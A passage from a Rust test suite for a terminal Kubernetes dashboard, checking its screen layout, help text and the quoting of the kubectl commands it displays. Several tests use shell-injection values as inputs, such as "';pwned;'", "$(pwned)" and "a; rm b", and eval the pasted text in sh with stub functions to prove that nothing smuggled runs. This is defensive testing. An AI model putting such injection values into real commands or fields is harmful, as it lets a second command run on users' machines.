            assert_eq!(prompt_row(&long), format!(" / {query}█   no match"));
        }
    }

    #[test]
    fn help_over_yaml_names_the_search_once_there_is_text() {
        let mut app = on_yaml(config_doc("tick".into()));
        assert_eq!(help_group(&mut app).1, ["Esc", "v", "/"]);
        keys(&mut app, "/tick");
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        assert_eq!(help_group(&mut app).1, ["Esc", "v", "/", "n · N"]);
    }

    use crate::app::pods_of_tests::{on_account, on_node, on_web as on_deployment, over_web};

    fn dollar(app: &App) -> String {
        command(app).to_string()
    }

    fn in_file(mut app: App, name: &str) -> App {
        app.raw_context = name.into();
        app.kubeconfig = Some("/srv/izmir.yaml".into());
        app
    }

    // A dialog over `op`, on the way to the question.
    fn asking_for(op: Op) -> App {
        let mut app = confirm::tests::dialog(crate::app::Stage::Asking);
        app.confirm.as_mut().unwrap().op = op;
        app
    }

    // Every command, with `@` where the flags of an added file belong.
    fn commands_to_aim() -> Vec<(App, &'static str)> {
        use crate::ops::{Edited, Target, Workload};
        let list = |filter: &str| {
            let mut app = on_logs(&["crash"], 24);
            app.filter = filter.into();
            app
        };
        let mut overview = connected();
        overview.tab = Tab::Overview;
        let popup = |name: &str| {
            let mut app = on_logs(&["crash"], 24);
            app.pods[0].name = name.into();
            app.detail = true;
            app
        };
        let (namespace, pod, uid) = (|| "lab".to_owned(), || "web-1".to_owned(), String::new);
        let exec = Op::Exec {
            namespace: namespace(),
            pod: pod(),
            uid: uid(),
            container: "app".into(),
            command: vec!["kubectl".into(), "sh".into()],
        };
        let forward = Op::PortForward {
            namespace: namespace(),
            pod: pod(),
            uid: uid(),
            remote: 80,
            local: 8080,
        };
        let edit = Op::Replace {
            target: Target {
                kind: Workload::Deployment,
                namespace: namespace(),
                name: "web".into(),
                uid: uid(),
            },
            from: Edited(json!({}).into()),
            object: Edited(json!({}).into()),
        };
        let mut draining = on_node();
        draining.confirm = confirm::tests::drain(crate::app::Stage::Asking, None).confirm;
        vec![
            (list(""), "kubectl@ get pods -A"),
            (
                overview,
                "kubectl@ cluster-info && kubectl@ describe nodes && kubectl@ get pods -A",
            ),
            (
                list("x kubectl $(y)"),
                "kubectl@ get pods -A | grep -iF 'x kubectl $(y)'",
            ),
            (popup("kubectl"), "kubectl@ describe pod kubectl -n lab"),
            (popup("-f"), "kubectl@ describe pod -n lab -- -f"),
            (
                asking_for(exec),
                "kubectl@ exec -it web-1 -n lab -c app -- kubectl sh",
            ),
            (
                asking_for(forward),
                "kubectl@ port-forward pod/web-1 8080:80 -n lab",
            ),
            (asking_for(edit), "kubectl@ edit deployment web -n lab"),
            (draining, "kubectl@ drain worker-2 --ignore-daemonsets"),
            (blank(), "kubectl@ cluster-info"),
        ]
    }

    #[test]
    fn a_command_for_an_added_file_names_the_file_and_the_context() {
        for (app, want) in commands_to_aim() {
            assert_eq!(dollar(&app), want.replace('@', ""), "without a file");
            let flags = " --kubeconfig /srv/izmir.yaml --context 'a; b'";
            let mut app = in_file(app, "a; b");
            assert_eq!(dollar(&app), want.replace('@', flags));
            let contexts = "kubectl --kubeconfig /srv/izmir.yaml config get-contexts";
            // kubectl takes an empty `--context` for none and goes to the current one of the file.
            for name in ["", "de\u{200b}v"] {
                app.raw_context = name.into();
                assert_eq!(dollar(&app), contexts, "{name:?}: {want}");
            }
            app.kubeconfig = None;
            assert_eq!(dollar(&app), want.replace('@', ""), "without a file");
        }
    }

    #[test]
    fn a_command_for_a_context_that_is_not_the_current_one_names_it() {
        for (mut app, want) in commands_to_aim() {
            app.off_current = true;
            app.raw_context = "a; b".into();
            assert_eq!(dollar(&app), want.replace('@', " --context 'a; b'"));
            for name in ["", "de\u{200b}v"] {
                app.raw_context = name.into();
                assert_eq!(dollar(&app), "kubectl config get-contexts", "{name:?}");
            }
            app.off_current = false;
            assert_eq!(dollar(&app), want.replace('@', ""), "the current one");
        }
    }

    // Every view with a line to check a refusal with, and that line, with `@` for the flags.
    fn views_with_a_check() -> Vec<(App, &'static str)> {
        let refused = || Some(broken(ApiFailure::Denied, "it is forbidden"));
        let kind = |failure| {
            let mut app = connected();
            app.tab = Tab::Resources;
            app.resources.error = Some(broken(failure, "no"));
            app
        };
        let mut fallback = on_pods();
        fallback.fallback = Some(Fallback {
            namespace: "shop".into(),
            reason: "pods is forbidden".into(),
        });
        let mut nodes = connected();
        (nodes.tab, nodes.nodes_error) = (Tab::Nodes, refused());
        let mut report = on_drain();
        report.pods_error = refused();
        report.drain.stale = true;
        refresh_reports(&mut report);
        let mut log = on_logs(&["crash"], 24);
        press(&mut log, 'l');
        let view = log.log.as_mut().unwrap();
        view.namespace = "lab".into();
        view.state = crate::app::LogState::Failed(broken(ApiFailure::Denied, "no"));
        let expired = "kubectl@ get nodes";
        vec![
            (failed(ApiFailure::LoginExpired, "no"), expired),
            (failed(ApiFailure::LoginRefused, "no"), expired),
            (
                failed(ApiFailure::Denied, "no"),
                "kubectl@ auth can-i --list",
            ),
            (failed(ApiFailure::NotFound, "no"), "kubectl@ cluster-info"),
            (fallback, "kubectl@ auth can-i list pods --all-namespaces"),
            (nodes, "kubectl@ auth can-i list nodes"),
            (report, "kubectl@ auth can-i list pods --all-namespaces"),
            (log, "kubectl@ auth can-i get pods/log -n lab"),
            (
                kind(ApiFailure::Denied),
                "kubectl@ auth can-i list deployments -A",
            ),
            (kind(ApiFailure::LoginExpired), expired),
            (
                kind(ApiFailure::NotFound),
                "kubectl@ api-resources --api-group=apps",
            ),
        ]
    }

    // What the view says, without its frame and with its rows joined; not the `$` line.
    fn said(width: u16, height: u16, app: &App) -> String {
        said_in(&screen(width, height, app))
    }

    fn said_in(rows: &[String]) -> String {
        let body = rows[3..rows.len() - 3].join(" ");
        let words = body.split(|c: char| c.is_whitespace() || c == '│');
        words
            .filter(|w| !matches!(*w, "" | "\\"))
            .collect::<Vec<_>>()
            .join(" ")
    }

    #[test]
    fn a_line_to_check_with_asks_the_cluster_on_the_screen() {
        let file = "/home/me/clusters/izmir.yaml";
        let name = "kubernetes-admin@kubernetes";
        for (mut app, want) in views_with_a_check() {
            for (width, height) in [(80, 24), (120, 36)] {
                (app.width, app.height) = (width, height);
                let shows = |app: &App, flags: &str| {
                    let text = said(width, height, app);
                    let want = format!("Check it yourself: {}", want.replace('@', flags));
                    assert!(
                        text.contains(&want),
                        "{want}: {:#?}",
                        screen(width, height, app)
                    );
                };
                app.raw_context = name.into();
                (app.kubeconfig, app.off_current) = (None, false);
                shows(&app, "");
                app.off_current = true;
                shows(&app, &format!(" --context {name}"));
                app.kubeconfig = Some(file.into());
                shows(&app, &format!(" --kubeconfig {file} --context {name}"));
            }
        }
    }

    #[test]
    fn the_notice_over_the_pods_grows_with_its_command_and_leaves_the_table() {
        let mut app = on_pods();
        app.fallback = Some(Fallback {
            namespace: "shop".into(),
            reason: "pods is forbidden".into(),
        });
        app.raw_context = "c".repeat(50);
        app.kubeconfig = Some(format!("/srv/{}/izmir.yaml", "d".repeat(85)).into());
        let text = said(80, 24, &app);
        assert!(text.contains("list pods --all-namespaces"), "{text}");
        assert!(text.contains("─ Pods"), "{text}");
        assert!(text.contains("NAMESPACE "), "{text}");
    }

    // Each text pasted into a shell where `pwned` is a command.
    fn assert_runs_no_name(texts: &[String]) {
        // To its own descriptor, or `$(pwned)` would swallow what it says.
        let mut script =
            String::from("exec 3>&1; kubectl() { :; }; pwned() { echo PWNED \"$at\" >&3; }\n");
        for (at, text) in texts.iter().enumerate() {
            let quoted = text.replace('\'', r"'\''");
            script.push_str(&format!("at={at}; ( eval '{quoted}' ) 2>/dev/null\n"));
        }
        script.push_str("at=; echo done; pwned\n");
        // By stdin: one argument has a limit of 128 KiB.
        let mut sh = std::process::Command::new("sh")
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        let mut stdin = sh.stdin.take().unwrap();
        let feed = std::thread::spawn(move || {
            std::io::Write::write_all(&mut stdin, script.as_bytes()).unwrap();
        });
        let out = String::from_utf8(sh.wait_with_output().unwrap().stdout).unwrap();
        feed.join().unwrap();
        let ran = out
            .lines()
            .find_map(|l| l.strip_prefix("PWNED ")?.parse().ok());
        let ran = ran.map(|at: usize| &texts[at]);
        assert!(ran.is_none(), "a paste ran the name:\n{}", ran.unwrap());
        assert_eq!(out, "done\nPWNED \n");
    }

    const NAME_ENDS: [&str; 6] = [
        "';pwned;'",
        "pwned",
        " pwned",
        "\\';pwned;'",
        "界界界界界界界界界界';pwned;'",
        "$(pwned)",
    ];

    // Every place where a row can end: the bare rows, and with the padding and the frame of the screen.
    #[test]
    fn a_command_that_goes_on_in_the_next_row_never_runs_a_name() {
        let mut texts = Vec::new();
        for (room, n) in [60, 76]
            .iter()
            .flat_map(|&r| (0..2 * r).map(move |n| (r, n)))
        {
            for end in NAME_ENDS {
                let letter = if n % 2 == 0 { "c" } else { "界" };
                let flags =
                    ShellCommand::from(" --context").word(&format!("{}{end}", letter.repeat(n)));
                let check = ShellCommand::from("kubectl auth can-i get pods/log");
                let check = check.namespace(Some("pwned")).to_cluster(&flags);
                let rows = command_rows("  ", &check, room);
                assert!(rows.iter().all(|r| undo::cells(r) <= room), "{rows:#?}");
                let framed = |edge: &str| -> Vec<String> {
                    let row = |r| format!("{edge} {r:room$} {edge}");
                    rows.iter().map(row).collect()
                };
                texts.extend([
                    rows.join("\n"),
                    framed("").join("\n"),
                    framed("│").join("\n"),
                ]);
            }
        }
        assert_runs_no_name(&texts);
    }

    // The rows from the sentence to the end of its command, as they stand on the screen.
    fn login_rows(width: u16, height: u16, app: &App) -> Vec<String> {
        let rows = screen(width, height, app);
        let from = rows.iter().position(|r| r.contains("Login needed."));
        let from = from.unwrap_or_else(|| panic!("{rows:#?}"));
        let is_over = |r: &String| {
            let text = r.trim_matches([' ', '│']);
            text.is_empty() || text.starts_with('╭')
        };
        rows.into_iter()
            .skip(from)
            .take_while(|r| !is_over(r))
            .collect()
    }

    // All of the text, and the command alone.
    fn assert_login_runs_no_name(width: u16, height: u16, app: fn() -> App) {
        let mut texts = Vec::new();
        let mut paste = |app: &App| {
            let text = login_rows(width, height, app).join("\n");
            let command = text.find("kubectl").expect("a command");
            texts.push(text[command..].to_owned());
            texts.push(text);
        };
        let lens = 0..usize::from(width) + 30;
        for (n, end) in lens.flat_map(|n| NAME_ENDS.map(|end| (n, end))) {
            let letter = ["c", "界", "e\u{301}"][n % 3];
            let name = format!("{}{end}", letter.repeat(n));
            let mut app = app();
            app.width = width;
            app.context = name.clone();
            paste(&app);
            // An added file: its path may be as bad as the name.
            app.raw_context = " pwned;pwned".into();
            app.kubeconfig = Some(format!("/srv/{name}").into());
            paste(&app);
        }
        assert_runs_no_name(&texts);
    }

    fn lost_login() -> App {
        let mut app = connected();
        app.login_lost = true;
        app
    }

    // Three tests, so that they run side by side. The block is as wide at both sizes.
    #[test]
    fn the_notice_of_a_lost_login_never_runs_a_name_at_80x24() {
        assert_login_runs_no_name(80, 24, lost_login);
    }

    #[test]
    fn the_notice_of_a_lost_login_never_runs_a_name_at_120x36() {
        assert_login_runs_no_name(120, 36, lost_login);
    }

    #[test]
    fn the_block_of_a_login_that_failed_never_runs_a_name() {
        assert_login_runs_no_name(80, 24, || failed(ApiFailure::LoginNeeded, "x"));
    }

    // Two views that wrap text themselves: they must not break such a row again.
    #[test]
    fn a_view_draws_the_rows_of_a_command_as_they_are() {
        for (n, letter) in (20..60).flat_map(|n| [(n, "界"), (n, "e\u{301}")]) {
            let mut first = failed(ApiFailure::DeniedIn("lab".into()), "no");
            let mut table = connected();
            table.tab = Tab::Resources;
            table.resources.error = Some(broken(ApiFailure::Denied, "no"));
            for app in [&mut first, &mut table] {
                app.off_current = true;
                app.raw_context = format!("{}a';pwned;'", letter.repeat(n));
                let rows = screen(80, 24, app);
                let bad = |r: &&String| r.trim_matches(['│', ' ']).starts_with("'");
                assert!(!rows.iter().any(|r| bad(&r)), "{n}: {rows:#?}");
            }
        }
    }

    #[test]
    fn the_rows_of_a_long_command_start_with_a_flag_or_a_fixed_word() {
        let command = |name: &str| {
            let flags = ShellCommand::from(" --context").word(name);
            ShellCommand::from("kubectl auth can-i list pods -A").to_cluster(&flags)
        };
        let rows = |name: &str| command_rows("  ", &command(name), 30);
        assert_eq!(
            rows("dev-cluster-1"),
            [
                "  kubectl \\",
                "    --context dev-cluster-1 \\",
                "    auth can-i list pods -A"
            ]
        );
        assert_eq!(
            rows(&"c".repeat(28)),
            [
                "  kubectl --context 'cccccc",
                "    cccccccccccccccccccccc' \\",
                "    auth can-i list pods -A"
            ]
        );
        assert_eq!(
            rows(&format!("{}'x", "c".repeat(30))),
            ["  kubectl --context 'cccccccc…"]
        );
        assert_eq!(
            command_rows("", &command("a b"), 80),
            [command("a b").to_string()]
        );
    }

    #[test]
    fn the_notice_over_the_pods_takes_no_room_from_a_popup() {
        let popup = |app: &App| {
            let rows = screen(80, 24, app).join("\n");
            let at = rows.find("esc close").unwrap_or_default();
            (rows[..at].lines().count(), rows)
        };
        let mut app = on_logs(&["crash"], 24);
        app.width = 80;
        app.detail = true;
        let (free, _) = popup(&app);
        app.fallback = Some(Fallback {
            namespace: "lab".into(),
            reason: "pods is forbidden".into(),
        });
        app.kubeconfig = Some("/home/me/clusters/izmir.yaml".into());
        app.raw_context = "kubernetes-admin@kubernetes".into();
        let (under, rows) = popup(&app);
        assert_eq!(under, free, "{rows}");
        for label in ["Status", "What it means", "Where", "Owner"] {
            assert!(rows.contains(label), "{label}: {rows}");
        }
    }

    #[test]
    fn a_command_that_is_empty_stays_empty_and_the_picker_keeps_its_own() {
        let run = |run| {
            asking_for(Op::RunNow {
                namespace: "lab".into(),
                name: "tick".into(),
                uid: String::new(),
                run,
            })
        };
        for name in ["dev", "de\u{200b}v"] {
            assert_eq!(dollar(&in_file(run(None), name)), "");
            let mut off = run(None);
            (off.raw_context, off.off_current) = (name.into(), true);
            assert_eq!(dollar(&off), "");
            let mut app = in_file(connected(), name);
            crate::app::open_contexts(
                &mut app,
                Ok((vec!["dev".into()], Clashes::new())),
                Default::default(),
                "dev",
            );
            assert_eq!(dollar(&app), "kubectl config get-contexts");
        }
    }

    fn key(app: &mut App, code: ratatui::crossterm::event::KeyCode) {
        use ratatui::crossterm::event::{KeyEvent, KeyModifiers};
        crate::app::handle_key(app, KeyEvent::new(code, KeyModifiers::NONE));
    }

    #[test]
    fn the_pods_of_an_object_say_whose_they_are_at_both_sizes() {
        let mut app = over_web();
        app.read_only = true;
        let narrow = screen(80, 24, &app);
        assert!(
            narrow[0].contains("│ v1.37.0  ns lab ") && narrow[0].contains("   dev   read-only "),
            "{}",
            narrow[0]
        );
        assert!(narrow[3].starts_with("╭─ Pods · of Deployment lab/web · 3 ──"));
        assert!(narrow[4].starts_with("│ NAMESPACE NAME  READY STATUS    RESTARTS AGE"));
        assert!(narrow[5].starts_with("│▶lab       web-1 "), "{}", narrow[5]);
        assert!(narrow[22].starts_with(" $ kubectl get pods -n lab -l app=web  "));
        assert_eq!(
            narrow[23].trim_end(),
            "  l logs  d describe  y YAML  ⏎ detail  / filter  esc back  ? help  q quit"
        );
        let wide = screen(120, 36, &app);
        assert!(wide[3].ends_with(" / filter · esc back ─╮"), "{}", wide[3]);
        assert_eq!(
            wide[35].trim_end(),
            "  l logs   d describe   y YAML   ⏎ detail   / filter   esc back   j/k move   b sort   ? help   q quit"
        );
        press(&mut app, '/');
        press(&mut app, '2');
        enter(&mut app);
        let wide = screen(120, 36, &app);
        assert!(wide[3].starts_with("╭─ Pods · of Deployment lab/web · 1 of 3 match ─"));
        assert!(wide[3].ends_with(" / filter · esc clear ─╮"));
        assert!(wide[35].contains("/ filter   esc clear   j/k move"));
        assert!(wide.iter().any(|r| r.contains("│ / 2 ")));
        press(&mut app, 'b');
        assert!(screen(120, 36, &app)[3].contains(" · 1 of 3 match · by restarts ─"));
    }

    // The rows of the box of `:`, without what is left and right of it.
    fn jump_box(width: u16, height: u16, app: &App) -> Vec<String> {
        let rows = screen(width, height, app);
        let edge = usize::from(width - 44) / 2;
        let cut = |r: &String| r.chars().skip(edge).take(44).collect::<String>();
        let top = rows.iter().position(|r| r.contains("─ Go to a kind ─"));
        let rows: Vec<String> = rows[top.expect("the box")..].iter().map(cut).collect();
        let end = rows.iter().position(|r| r.starts_with('╰'));
        rows[..=end.expect("its border")].to_vec()
    }

    #[test]
    fn the_go_to_box_is_drawn_as_designed_at_both_sizes() {
        for (width, height) in [(80, 24), (120, 36)] {
            let mut app = on_deployment();
            let below = dollar(&app);
            for c in ":pv".chars() {
                press(&mut app, c);
            }
            assert_eq!(
                jump_box(width, height, &app),
                [
                    "╭─ Go to a kind ───────────────────────────╮",
                    "│ : pv█                                    │",
                    "│▶pv    PersistentVolumes                  │",
                    "│ pvc   PersistentVolumeClaims             │",
                    "╰──────────────────────────── ⏎ open  esc ─╯",
                ]
            );
            let gap = if width == 80 { "  " } else { "   " };
            let keys = ["type a kind", "↑↓ move", "⏎ open", "esc close"].join(gap);
            let rows = screen(width, height, &app);
            assert_eq!(rows.last().unwrap().trim_end(), format!("  {keys}"));
            assert_eq!(dollar(&app), below, "the command of the tab below");
        }
    }

    #[test]
    fn the_go_to_box_says_what_it_does_not_know_and_stays_where_it_was() {
        let top = |app: &App| {
            let rows = screen(80, 24, app);
            rows.iter().position(|r| r.contains("─ Go to a kind ─"))
        };
        let mut app = on_deployment();
        press(&mut app, ':');
        let first = top(&app);
        assert!(first.is_some());
        for c in "xyz".chars() {
            press(&mut app, c);
        }
        assert_eq!(top(&app), first, "the typed text does not move");
        assert_eq!(
            jump_box(80, 24, &app)[1..3],
            [
                "│ : xyz█                                   │",
                "│ No kind is called \"xyz\".                 │",
            ]
        );
        for _ in 0..60 {
            press(&mut app, 'w');
        }
        let rows = jump_box(80, 24, &app);
        assert_eq!(rows.len(), 4, "{rows:#?}");
        assert!(
            rows[1].starts_with("│ : …www") && rows[1].ends_with("w█ │"),
            "{}",
            rows[1]
        );
        assert!(
            rows[2].starts_with("│ No kind is called \"…www"),
            "{}",
            rows[2]
        );
        assert!(rows[2].ends_with("w\". │"), "{}", rows[2]);
    }

    #[test]
    fn the_go_to_box_lists_every_kind_and_scrolls_to_the_highlighted_one() {
        use ratatui::crossterm::event::KeyCode;
        let mut app = on_deployment();
        press(&mut app, ':');
        let wide = jump_box(120, 36, &app);
        assert_eq!(wide.len(), 28, "25 places, the text and the border");
        assert!(wide[2].starts_with("│▶po       Pods "), "{}", wide[2]);
        assert!(wide[7].starts_with("│          Jobs "), "{}", wide[7]);
        assert!(wide[2].ends_with('│'), "no scrollbar: {}", wide[2]);
        let narrow = jump_box(80, 24, &app);
        assert_eq!(narrow.len(), 18, "the whole body");
        assert!(narrow[2].ends_with('▲'), "a scrollbar: {}", narrow[2]);
        assert!(!narrow.join("").contains("Events"));
        (0..24).for_each(|_| key(&mut app, KeyCode::Down));
        let narrow = jump_box(80, 24, &app);
        assert!(
            narrow[16].starts_with("│▶ev       Events "),
            "{}",
            narrow[16]
        );
        assert!(narrow[1].starts_with("│ : █ "), "the text stays on top");
    }

    #[test]
    fn an_unreadable_object_does_not_put_its_key_before_those_of_the_go_to_box() {
        let mut app = on_deployment();
        app.pods_error = Some(Failure {
            kind: ApiFailure::Unreadable,
            text: "x".into(),
        });
        assert!(screen(80, 24, &app)[23].contains("r try again"));
        press(&mut app, ':');
        assert!(screen(80, 24, &app)[23].starts_with("  type a kind  "));
    }

    #[test]
    fn the_command_of_an_objects_pods_has_one_l_before_the_sort_and_the_grep() {
        let mut app = over_web();
        let filter = |app: &mut App, text: &str| {
            app.pods_of.as_mut().expect("the pods of an object").filter = text.into();
        };
        for (text, end) in [
            ("", "-l app=web"),
            ("front", "-l app=web | grep -i front"),
            ("tier=front", "-l 'app=web,tier=front'"),
            ("=x", "-l app=web | grep -i '=x'"),
        ] {
            filter(&mut app, text);
            assert_eq!(dollar(&app), format!("kubectl get pods -n lab {end}"));
        }
        filter(&mut app, "front");
        app.pod_sort = crate::app::PodSort::Age;
        assert_eq!(
            dollar(&app),
            "kubectl get pods -n lab -l app=web --sort-by=.metadata.creationTimestamp | grep -i front"
        );
        filter(&mut app, "");
        app.detail = true;
        assert_eq!(dollar(&app), "kubectl describe pod web-1 -n lab");
    }

    #[test]
    fn a_selector_with_expressions_is_quoted_in_the_command() {
        use k8s_openapi::apimachinery::pkg::apis::meta::v1::LabelSelector;
        let selector: LabelSelector = from_value(json!({"matchLabels": {"app": "a; rm b"},
            "matchExpressions": [{"key": "t", "operator": "NotIn", "values": ["x", "y"]},
                {"key": "old", "operator": "DoesNotExist"}]}))
        .unwrap();
        let mut app = over_web();
        app.pods_of.as_mut().expect("the pods of an object").pick =
            crate::app::PodPick::Labels(selector.try_into().unwrap());
        assert_eq!(
            dollar(&app),
            "kubectl get pods -n lab -l 'app=a; rm b,t notin (x,y),!old'"
        );
    }

    #[test]
    fn an_object_without_a_pod_says_so_and_how_to_go_back() {
        let mut app = on_deployment();
        app.selected = 0;
        press(&mut app, 'P');
        let all = screen(80, 24, &app).join("\n");
        assert!(
            all.contains(" No pod matches Deployment lab/api. "),
            "{all}"
        );
        assert!(all.contains(" esc  go back "), "{all}");
        assert!(!all.contains("out of date"), "{all}");
        app.pods_error = Some(Failure {
            kind: ApiFailure::Unreachable,
            text: "x".into(),
        });
        let all = screen(80, 24, &app).join("\n");
        let stale = " The pod list is out of date, so one may be missing. ";
        assert!(all.contains(stale), "{all}");
        app.pods_error = None;
        press(&mut app, '/');
        press(&mut app, 'x');
        let all = screen(80, 24, &app).join("\n");
        assert!(all.contains("No pod name contains \"x\"."), "{all}");
    }

    #[test]
    fn p_is_the_last_hint_of_resources_and_the_first_to_go() {
        let without = |app: &App, width| {
            let line = screen(width, 36, app)[35].trim_end().to_owned();
            line.replace("   P pods", "").replace("  P pods", "")
        };
        let bare = |mut app: App| {
            app.resources.rows.iter_mut().for_each(|r| r.pods = None);
            app
        };
        for (kind, read_only) in [
            (crate::k8s::KindId::Deployment, true),
            (crate::k8s::KindId::Deployment, false),
            (crate::k8s::KindId::Service, true),
        ] {
            for filter in ["", "web"] {
                let set = |mut app: App| {
                    (app.resources.kind, app.read_only) = (kind, read_only);
                    app.resources.row_filter = filter.into();
                    app.selected = 0;
                    app
                };
                let (with, old) = (set(on_deployment()), set(bare(on_deployment())));
                assert!(crate::app::offers_pods_of(&with) && !crate::app::offers_pods_of(&old));
                for width in 80..=200 {
                    assert_eq!(
                        without(&with, width),
                        without(&old, width),
                        "{kind:?} {width}"
                    );
                }
                assert!(screen(200, 36, &with)[35].contains("   P pods   ? help   q quit"));
            }
        }
        let mut app = on_deployment();
        app.read_only = true;
        assert!(screen(120, 36, &app)[35].contains("n namespace   P pods   ? help"));
    }

    // Also in write mode, whose closing note is another one.
    fn own_keys(app: &mut App) -> Vec<String> {
        let rows = help_rows(app, 80, 24);
        let own = rows.iter().skip_while(|r| !r.starts_with("  On ")).skip(1);
        let key = |r: &String| r.trim().split("  ").next().unwrap_or("").to_owned();
        own.map(key).collect()
    }

    fn has_help_row(app: &mut App, row: &str) -> bool {
        help_rows(app, 80, 24).iter().any(|r| r == row)
    }

    #[test]
    fn help_over_a_view_says_that_esc_clears_the_search_before_it_closes() {
        let mut log = on_logs(&["crash"], 36);
        press(&mut log, 'l');
        assert_eq!(help_group(&mut log).1, ["Esc", "p", "S"], "no line yet");
        answer(&mut log, &["one"]);
        let yaml = on_lines(&["one"]);
        for mut app in [log, describing(24), yaml] {
            let (close, clear) = (
                "  Esc               close view",
                "  Esc               clear search / close view",
            );
            assert!(has_help_row(&mut app, close));
            keys(&mut app, "/one");
            push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
            assert!(has_help_row(&mut app, clear));
            let own = help_group(&mut app).1;
            assert_eq!(own[..3], ["Esc", "/", "n · N"]);
            push(&mut app, ratatui::crossterm::event::KeyCode::Esc);
            assert!(has_help_row(&mut app, close));
            assert!(!help_group(&mut app).1.contains(&"n · N".to_owned()));
        }
    }

    #[test]
    fn help_on_nodes_names_the_filter_also_when_it_hides_every_node() {
        let mut app = three_nodes("no-such-node");
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        assert_eq!(help_group(&mut app).1, ["Esc", "/"]);
        push(&mut app, ratatui::crossterm::event::KeyCode::Esc);
        assert_eq!(help_group(&mut app).1, ["Enter", "Esc", "/", "d · y"]);
        assert!(has_help_row(
            &mut app,
            "  Esc               close popup / clear filter"
        ));
    }

    #[test]
    fn nodes_and_pods_name_no_row_key_without_a_row() {
        use ratatui::crossterm::event::KeyCode::{Enter, Esc};
        let nodes = "/ filter | ? help | q quit";
        let pods = "/ filter | n namespace | ? help | q quit";
        for (mut app, empty) in [(on_node(), nodes), (on_pods(), pods)] {
            app.read_only = false;
            let full = hints(&app);
            assert!(full.contains(&DETAIL_HINT) && full.contains(&MOVE_HINT));
            press(&mut app, '/');
            for c in "zzz".chars() {
                press(&mut app, c);
            }
            push(&mut app, Enter);
            assert_eq!(hints(&app).join(" | "), empty);
            push(&mut app, Esc);
            assert_eq!(hints(&app), full);
            (app.nodes, app.pods) = (vec![], vec![]);
            assert_eq!(hints(&app).join(" | "), empty);
        }
        let mut picking = on_pods();
        picking.pods.clear();
        press(&mut picking, 'n');
        assert!(hints(&picking).contains(&MOVE_HINT));
    }

    #[test]
    fn p_is_named_on_nodes_and_service_accounts_only_where_it_works() {
        for mut app in [on_node(), on_account()] {
            app.read_only = true;
            for (listed, named) in [(true, true), (false, false)] {
                app.pods_listed = listed;
                assert_eq!(hints(&app).contains(&PODS_HINT), named);
                assert_eq!(help_group(&mut app).1.contains(&"P".to_owned()), named);
            }
        }
    }

    #[test]
    fn the_new_hints_are_the_first_to_go_on_nodes_and_pods() {
        for (mut app, new) in [
            (on_node(), &[PODS_HINT, "/ filter"][..]),
            (on_pods(), &["b sort"]),
        ] {
            app.read_only = false;
            let all = hints(&app);
            assert!(new.iter().all(|h| all.contains(h)), "{all:?}");
            for width in 30..200 {
                let line = fit_hints(&all, width, "  ");
                let shown = |h: &&str| line.split("  ").any(|part| part == *h);
                let kept = new.iter().filter(|h| shown(h)).count();
                assert!(kept == 0 || all.iter().filter(|h| !new.contains(h)).all(shown));
                assert!(shown(&"/ filter") || !shown(&PODS_HINT), "{line}");
            }
        }
    }

    // At 80 columns the popup never adds its blank lines, so a higher screen shows every row.
    fn assert_help_is_whole(app: &mut App, what: &str) {
        for read_only in [true, false] {
            app.read_only = read_only;
            let all = help_rows(app, 80, 60);
            assert_eq!(help_rows(app, 80, 24), all, "{what} {read_only}");
            assert!(
                all.iter()
                    .all(|r| !r.contains('…') && r.chars().count() < 52)
            );
        }
    }

    #[test]
    fn no_help_is_cut_at_80x24_on_any_tab_kind_and_view() {
        for tab in crate::app::TABS {
            for mut app in [on_problems(), on_deployment(), on_node(), over_web()] {
                app.tab = tab;
                assert_help_is_whole(&mut app, &format!("{tab:?}"));
            }
        }
        for report in crate::app::REPORTS {
            let mut app = on_drain();
            app.report = report;
            assert_help_is_whole(&mut app, &format!("{report:?}"));
        }
        for kind in crate::k8s::KINDS {
            for mut app in [on_deployment(), on_account()] {
                app.resources.kind = kind.id;
                assert_help_is_whole(&mut app, kind.title);
            }
        }
        for suspended in [true, false] {
            assert_help_is_whole(&mut on_cronjob(suspended), "a CronJob");
        }
        let mut all = on_pod(&THREE, 24);
        pick_all(&mut all);
        assert!(all.log.as_ref().unwrap().all);
        assert_help_is_whole(&mut all, "a log of all containers");
        for view in ['l', 'd', 'y'] {
            let mut app = on_logs(&["crash"], 24);
            press(&mut app, view);
            assert_help_is_whole(&mut app, &format!("{view} opening"));
        }
        let mut log = on_logs(&["crash"], 24);
        press(&mut log, 'l');
        answer(&mut log, &["one"]);
        for (mut app, what) in [
            (log, "log"),
            (describing(24), "describe"),
            (on_yaml(config_doc("one".into())), "YAML"),
        ] {
            assert_help_is_whole(&mut app, what);
            keys(&mut app, "/one");
            push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
            assert_help_is_whole(&mut app, what);
        }
        for mut app in [on_problems(), on_deployment(), on_node(), over_web()] {
            app.detail = true;
            assert_help_is_whole(&mut app, "popup");
        }
    }

    fn on_cronjob(suspended: bool) -> App {
        let mut app = on_deployment();
        app.resources.kind = crate::k8s::KindId::CronJob;
        let at = app.selected;
        app.resources.rows[at].suspended = Some(suspended);
        app
    }

    #[test]
    fn no_help_is_cut_at_80x24_under_the_notice_of_a_lost_login() {
        let mut pods = over_web();
        key(&mut pods, ratatui::crossterm::event::KeyCode::Down);
        for (mut app, what) in [(on_cronjob(false), "a CronJob"), (pods, "Pods")] {
            (app.login_lost, app.width) = (true, 80);
            let notice = &screen(80, 24, &app)[3];
            assert!(notice.contains("Login needed"), "{what}: {notice}");
            assert_help_is_whole(&mut app, what);
        }
    }

    #[test]
    fn the_help_on_cronjobs_names_z_and_h_only_where_they_work() {
        for (suspended, row) in [
            (false, "  z · h             suspend · run now"),
            (true, "  z · h             resume · run now"),
        ] {
            let mut app = on_cronjob(suspended);
            let rows = help_rows(&mut app, 80, 24);
            assert!(rows.iter().any(|r| r == row), "{row}: {rows:#?}");
            app.read_only = true;
            let read = help_rows(&mut app, 80, 24);
            (app.read_only, app.name_clash) = (false, true);
            for rows in [read, help_rows(&mut app, 80, 24)] {
                let named = |r: &String| r.contains("suspend") || r.contains("run now");
                assert!(!rows.iter().any(named), "{rows:#?}");
            }
        }
    }

    #[test]
    fn the_help_names_y_beside_c_only_where_an_object_is_selected() {
        const BOTH: &str = "  r · C · Y         try again · copy $ line · name";
        const ONLY_C: &str = "  r · C             try again · copy $ line";
        let mut no_match = on_pods();
        no_match.filter = "zzz".into();
